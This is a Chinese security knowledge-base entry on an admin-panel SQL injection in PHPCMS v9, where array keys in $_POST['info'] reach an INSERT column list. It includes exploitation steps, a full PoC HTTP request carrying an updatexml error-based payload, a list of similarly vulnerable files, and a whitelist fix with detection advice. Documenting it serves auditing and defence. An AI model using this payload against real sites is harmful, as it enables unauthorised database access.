---
id: web-generic-sqli-phpcms-sitemodel-field-add-info-array-key-insert
title: PHPCMS v9 后台模型字段添加 SQL 注入：db->insert($_POST['info']) 整数组入库，键可控闭合列清单 → updatexml 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: phpcms-sitemodel-field-add-info-array-key-insert-sqli
tags:
- php
- phpcms
- cms
- sqli
- insert
- array-key
- error-based
- updatexml
- admin-panel
- source-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1509
  verified_at: '2026-12-22T06:29:04+08:00'
  notes: 已对照原文正文核对：sitemodel_field add 将 POST info 整数组交 db insert、数组键可控闭合列清单并以 updatexml 报错回显、每次需改 field 值防字段重复及十余同类文件清单均与原文一致；原图未落盘，未复跑
url: /docs/web/generic/sqli/web-generic-sqli-phpcms-sitemodel-field-add-info-array-key-insert/
draft: false
kb_aliases:
- PHPCMS 模型字段添加 SQL 注入
- sitemodel_field add info 数组注入
- PHPCMS info 数组键可控
- db->insert 数组键列清单闭合
- PHPCMS 后台 updatexml 注入
- PHPCMS 后台报错注入
---

## 一句话结论

PHPCMS v9 后台“内容相关设置 > 模型管理 > 字段管理 > 添加字段”对应的 `content/sitemodel_field.php::add()` 第 51 行把整个 `$_POST['info']` 数组直接交给 `$this->db->insert()`，数组键成为 INSERT 语句的列名且仅经过 `add_special_char` 的弱处理；攻击者额外提交一个含反引号/括号/引号的恶意键，即可闭合原列清单并内嵌 `) VALUES (...)` 与 `or updatexml(1,concat(0x7e,(version())),0) or`，在后台会话下做报错注入回显数据库版本/用户/数据（全局 `addslashes` 只转义值，不转义数组键）。同文件 `edit` 的 update 及十余个后台模块存在同样的“数组直传入库”模式。

## 原理

- **可控的数组键变成 SQL 标识符**：`sitemodel_field.php::add()` 直接 `$this->db->insert($_POST['info'])`；`model.class.php::insert` → `db_mysqli.class.php::insert` 第 193 行对数组键值调用 `add_special_char` 处理，第 201 行 `execute` 执行。`add_special_char` 会给普通字段名加反引号，并做一些关键字“替换为空”的检查（原文评价其“基本上没有做任何防护处理”）；但 PHP 表单解析允许 `info[任意字符串]` 生成任意数组键，键最终以 `(k1,k2,...)` 形式拼进 `INSERT INTO ... (...) VALUES (...)` 的列名位置。
- **addslashes 不保护数组键**：PHPCMS 全局转义只递归处理数组的**值**，键保持原样，因此键里的单引号、反引号、`)`、`VALUES` 等都能原样进入 SQL；同时值侧被转义，所以真正的注入载体只能放在键里。
- **列/值对齐的构造**：
  - 正常提交的 19 个 `info[...]` 字段（formtype、issystem、field、name…modelid）占 19 列；
  - 额外恶意键以 `` `test`,`setting`,`siteid`,`unsetgroupids`,`unsetroleids`) VALUES ('text','0','heiheihei3','heiheiheihei'or updatexml(1,concat(0x7e,(version())),0) or'','','','','0','','','','0','1','0','1','1','0','0','12','1234\'','{"size":"50","defaultvalue":"","ispassword":"0"}','1','','')# `` 形式出现：先补 5 个列名共 24 列，再用 `) VALUES (` 给出 24 个值，其中第 4 个值用 `'heiheiheihei'or updatexml(...) or''` 触发报错；末尾 `#` 注释掉 ORM 追加的 `) VALUES ('1234')`。
  - 报错表达式 `concat(0x7e,(version()))` 不含引号，不受值侧 addslashes 影响；回显 XPath syntax error 中出现数据库版本/用户等。
- **同文件 edit 与批量同模式文件**：`edit()` 同样把 `$_POST['info']` 直接传入做 update 型注入；下列后台文件的 add/edit 亦同（原文清单）：`content/type_manage.php`、`content/workflow.php`、`formguide/formguide.php`、`member/member.php`、`member/member_menu.php`、`member/member_modelfield.php`、`poster/poster.php`、`poster/space.php`、`search/search_type.php`、`special/content.php`、`special/special.php`、`admin/badword.php`、`admin/category.php`、`admin/copyfrom.php`、`admin/ipbanned.php`、`admin/keylink.php`、`admin/menu.php`、`admin/position.php`、`admin/role.php`、`admin/urlrule.php`。
- **限制**：值侧 `addslashes` 阻止在值里引入引号，文章指出因此该点不能直接 `INTO OUTFILE`；它主要提供后台报错/布尔注入读取数据库数据。原文还提到“先 insert 进数据库再找二次入库点 getshell”的思路但未找到落点、未展开。

## 触发条件

- 已登录 PHPCMS v9 后台，账号具备“内容 > 内容相关设置 > 模型管理 > 字段管理”添加字段权限；请求带有效 `pc_hash`（原文测试为 `phpcms_v9.6.3_GBK` 环境，未声明受影响版本区间）。
- `sitemodel_field.php::add()` 将 `$_POST['info']` 原样交给 `db->insert()`；目标版本字段数量/顺序需与 payload 对齐（原文 payload 按当时 19 个普通键 + 5 个恶意列共 24 列构造）。
- MySQL 版本支持 `updatexml` 且错误回显到响应。
- 全局 `addslashes` 只作用于数组值，数组键未被转义或白名单过滤。

## 利用步骤

1. 登录后台，进入“内容 > 内容相关设置 > 模型管理”，选择模型进入字段管理，点击添加字段，随便填写后抓取 `POST /index.php?m=content&c=sitemodel_field&a=add` 请求。
2. 保留表单正常字段（`info[formtype]`、`info[issystem]`、`info[field]`、`info[name]`…`info[modelid]` 及 `setting[...]`），在 `info` 数组末尾追加恶意键（按目标字段数对齐 `) VALUES (...)` 的值个数）。
3. 发送请求；按原文提示每次尝试修改 `info[field]` 的值（如 `heiheihei9`），否则数据库会报字段重复错误而干扰。
4. 在响应/报错中读取 `updatexml` 回显（如 `XPATH syntax error: '~5.7.xx'`）；把 `version()` 换成 `user()`、`database()` 或用 `concat`/`hex` 逐段读表名数据（保持无引号写法）。
5. 修复：在 add/edit 前用固定键白名单 `unset` 掉 `$_POST['info']` 中的非法键，或按固定字段显式构造数组。

## PoC

`POST /index.php?m=content&c=sitemodel_field&a=add`（节选为原文字段与恶意键；`%23` 为 `#`）：

```http
POST /index.php?m=content&c=sitemodel_field&a=add HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <admin session>

info[formtype]=text&issystem=0&info[issystem]=0&info[field]=heiheihei9&info[name]=heiheiheihei&info[tips]=&setting[size]=50&setting[defaultvalue]=&setting[ispassword]=0&info[formattribute]=&info[css]=&info[minlength]=0&info[maxlength]=&info[pattern]=&pattern_select=&info[errortips]=&info[isunique]=0&info[isbase]=1&info[issearch]=0&info[isadd]=1&info[isfulltext]=1&info[isomnipotent]=0&info[isposition]=0&info[modelid]=12&dosubmit=%CC%E1%BD%BB&pc_hash=xxxxx&info[`test`,`setting`,`siteid`,`unsetgroupids`,`unsetroleids`) VALUES ('text','0','heiheihei3','heiheiheihei'or updatexml(1,concat(0x7e,(version())),0) or'','','','','0','','','','0','1','0','1','1','0','0','12','1234\'','{"size":"50","defaultvalue":"","ispassword":"0"}','1','','')%23]=1234
```

说明：恶意键中 24 个值与 19 个正常键 + 5 个恶意列名一一对应；若目标版本字段数不同，需按实际 `db->insert` 接受的列数增减值项。成功标志是响应出现 `updatexml` 的 XPATH 报错回显。

## 变体与关联

- **同文其它后台注入**：[[web-generic-sqli-phpcms-message-search-extract-where-array-key-outfile]]（`extract` 变量覆盖 + `to_sqls` 数组键，可 INTO OUTFILE）、[[web-generic-sqli-phpcms-poster-stat-group-orderby-updatexml]]（`poster stat` 的 `group` 拼 GROUP BY）。入口/sink 不同，非同链。
- **同类“数组键进 INSERT”手法**：[[web-generic-sqli-lmxcms-insert-column-key-values-injection]]、[[web-generic-sqli-pbootcms-insert-array-key-column-injection]]、[[web-generic-sqli-php-arr2sql-array-key-update-injection]]。
- **同模式文件扩展**：上文列出的十余个后台模块 add/edit 都是 `insert/update($_POST['info'])` 模式，发现一处后可按同样 payload 结构平移（字段数需按各表对齐）。
- **原文提及的二次入库思路**：先把 `INTO OUTFILE` 所需字符串 insert 入库，再找回显/二次拼接点 getshell；原文未找到落点，仅作为思路记录。

## 检测与防御

- **键白名单（原文修复方案之一）**：在 `sitemodel_field.php` 第 50 行后加入：
  ```php
  $fields = array('modelid', 'field', 'minlength', 'maxlength','formtype','setting','siteid','unsetgroupids','unsetroleids');
  foreach ($_POST['info'] as $k=>$value) {
      if (!in_array($k, $fields)) unset($_POST['info'][$k]);
  }
  ```
  或按固定字段显式构造 insert 数组（原文另一种修复）。
- **框架层**：ORM 的 insert/update 不应接受原始请求数组，字段名必须来自模型定义；对标识符做 `^[a-zA-Z0-9_]+$` 校验，拒绝含反引号、括号、引号、注释符的键；`add_special_char` 式的“关键字替换为空”不等同防护。
- **数据库与权限**：后台权限最小化；数据库错误不回显给客户端；对 ` INFORMATION_SCHEMA` 等查询做审计。
- **检测**：POST 字段名（不是值）中出现反引号、`)`、`values`、`updatexml`、`#`、`/**/`；WAF 需同时检查参数名与参数值；后台慢查询/报错日志中出现异常 `INSERT INTO ... VALUES` 结构。
